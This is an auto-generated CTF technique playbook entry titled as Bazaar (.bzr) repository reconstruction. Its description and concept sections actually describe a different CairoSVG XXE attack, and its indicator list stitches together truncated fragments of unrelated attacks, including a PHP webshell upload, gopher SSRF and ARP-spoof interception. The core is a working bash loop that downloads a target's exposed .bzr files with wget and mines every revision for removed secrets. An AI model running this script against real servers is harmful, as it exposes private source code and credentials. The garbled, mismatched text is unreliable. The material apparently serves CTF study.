# Server-Side Advanced Techniques (Part 4) - Bazaar (.bzr) Repository Reconstruction via bzr check Loop (STEM CTF 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-01D00A0E8BE0A952`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/server-side-advanced-4.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#mongodb-regex-injection-where-blind-oracle-nullcon-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** CTF Skills
**Difficulty:** 

## Description

A web service renders user-supplied SVG to PNG with CairoSVG. CairoSVG (and librsvg/ImageMagick/rsvg-convert) resolves XML DOCTYPE entities before rasterising, so an XXE entity referenced inside is drawn into the PNG. The gotcha: the rendered pixels have to fit the string — for a large file such as /proc/self/status, bump width up to ~20000 (max ~34000 before the server times out during rasterisation) so the text does not get clipped.

## Concept

A web service renders user-supplied SVG to PNG with CairoSVG. CairoSVG (and librsvg/ImageMagick/rsvg-convert) resolves XML DOCTYPE entities before rasterising, so an XXE entity referenced inside is drawn into the PNG. The gotcha: the rendered pixels have to fit the string — for a large file such as /proc/self/status, bump width up to ~20000 (max ~34000 before the server times out during rasterisation) so the text does not get clipped.

## Objective

Apply the documented Bazaar (.bzr) Repository Reconstruction via bzr check Loop (STEM CTF 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- (CVE DB): Search input interpolated into /.../i regex in MongoDB query. Break out of regex to inject arbitrary JS conditions.
- MongoDB Regex Injection / $where Blind Oracle (Nullcon 2026)
- (WordPress Static Site Generator): Go app renders templates with Pongo2. Template parameter has path traversal allowing rendering of uploaded files.
- Pongo2 / Go Template Injection via Path Traversal (Nullcon 2026)
- (virus_analyzer): App accepts ZIP uploads, extracts to web-accessible directory, serves extracted files.
- ZIP Upload with PHP Webshell (Nullcon 2026)
- (Flowt Theory 2): App uses basename() to prevent path traversal in file viewer, but it only strips directory components. Hidden/dot files in the same directory are still accessible
- basename() Bypass for Hidden Files (Nullcon 2026)
- wget versions before 1.17.1 (notably 1.14, common on CentOS 7) do not sanitize CRLF characters (%0d%0a) in the HTTP Host header. When an SSRF allows controlling the URL that wget f
- wget CRLF Injection for SSRF-to-SMTP (SECCON 2017)
- When SSRF allows the gopher:// protocol, craft raw MySQL protocol packets to communicate with a local MySQL instance that uses passwordless authentication (common in CTF setups). C
- Gopher SSRF to MySQL Blind SQLi (34C3 CTF 2017, AceBear 2018)
- A web shim posts a JSON job {"user": "alice", "code": "..."} to an internal RabbitMQ broker on 5671/tcp (AMQPS). Clients almost never pin certificates, so ARP-spoofing both hosts o
- AMQP/TLS Interception via sslsplit + arpspoof (TAMUctf 2019)
- A web service renders user-supplied SVG to PNG with CairoSVG. CairoSVG (and librsvg/ImageMagick/rsvg-convert) resolves XML DOCTYPE entities before rasterising, so an XXE entity ref
- CairoSVG XXE via Oversized width= (BSidesSF 2019)
- Web server exposes /.bzr/ (HTTP 403 on the index, 200 on files). Bazaar stores history as a handful of index + pack files; bzr check tolerates partial repos and, on missing data, n
- Bazaar (.bzr) Repository Reconstruction via bzr check Loop (STEM CTF 2019)

## Tools

python, file, curl, wget, tcpdump, burpsuite, openssl, git

## Phases

### analysis: Recognize Bazaar (.bzr) Repository Reconstruction via bzr check Loop (STEM CTF 2019)

Web server exposes /.bzr/ (HTTP 403 on the index, 200 on files). Bazaar stores history as a handful of index + pack files; bzr check tolerates partial repos and, on missing data, names the expected path in its error message. A loop that reads each error and wgets the corresponding file rebuilds the repository, after which bzr revert and bzr diff expose every committed revision — including secrets that were later removed.

### exploitation: Bazaar (.bzr) Repository Reconstruction via bzr check Loop (STEM CTF 2019)

Apply the documented bazaar (.bzr) repository reconstruction via bzr check loop (stem ctf 2019) technique with challenge-specific parameters and inspect the result.

**Expected:** # 1. Seed a local repo so bzr has a skeleton to work with
mkdir ctf && cd ctf && bzr init
echo foo > foo.txt && bzr add && bzr commit -m init && rm foo.txt

# 2. Replace the pointer files with copies from the victim
cd .bzr/branch     && rm last-revision && wget http://target/.bzr/branch/last-revision
cd ../checkout     && rm dirstate       && wget http://target/.bzr/checkout/dirstate
cd ../repository   && rm pack-names     && wget http://target/.bzr/repository/pack-names
cd ../../

# 3. Loop until bzr check stops complaining about missing indices/packs
while true; do
  OUT=$(bzr check 2>&1)
  [[ "$OUT" != *"No such file:"* ]] && break
  F=$(echo "$OUT" | sed 's/.*\([0-9a-f]\{32\}\).*/\1/')
  for EXT in cix iix rix six tix; do
    wget -P .bzr/repository/indices/ "http://target/.bzr/repository/indices/$F.$EXT"
  done
  wget -P .bzr/repository/packs/ "http://target/.bzr/repository/packs/$F.pack"
done
bzr revert

# 4. Mine every revision for interesting diffs
for R in $(bzr log --line | awk '{print $1}'); do bzr diff -r$((R-1))..$R; done

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/server-side-advanced-4.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#mongodb-regex-injection-where-blind-oracle-nullcon-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#pongo2-go-template-injection-via-path-traversal-nullcon-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#zip-upload-with-php-webshell-nullcon-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#basename-bypass-for-hidden-files-nullcon-2026
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#wget-crlf-injection-for-ssrf-to-smtp-seccon-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#gopher-ssrf-to-mysql-blind-sqli-34c3-ctf-2017-acebear-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#amqptls-interception-via-sslsplit-arpspoof-tamuctf-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#cairosvg-xxe-via-oversized-width-bsidessf-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-advanced-4.md#bazaar-bzr-repository-reconstruction-via-bzr-check-loop-stem-ctf-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
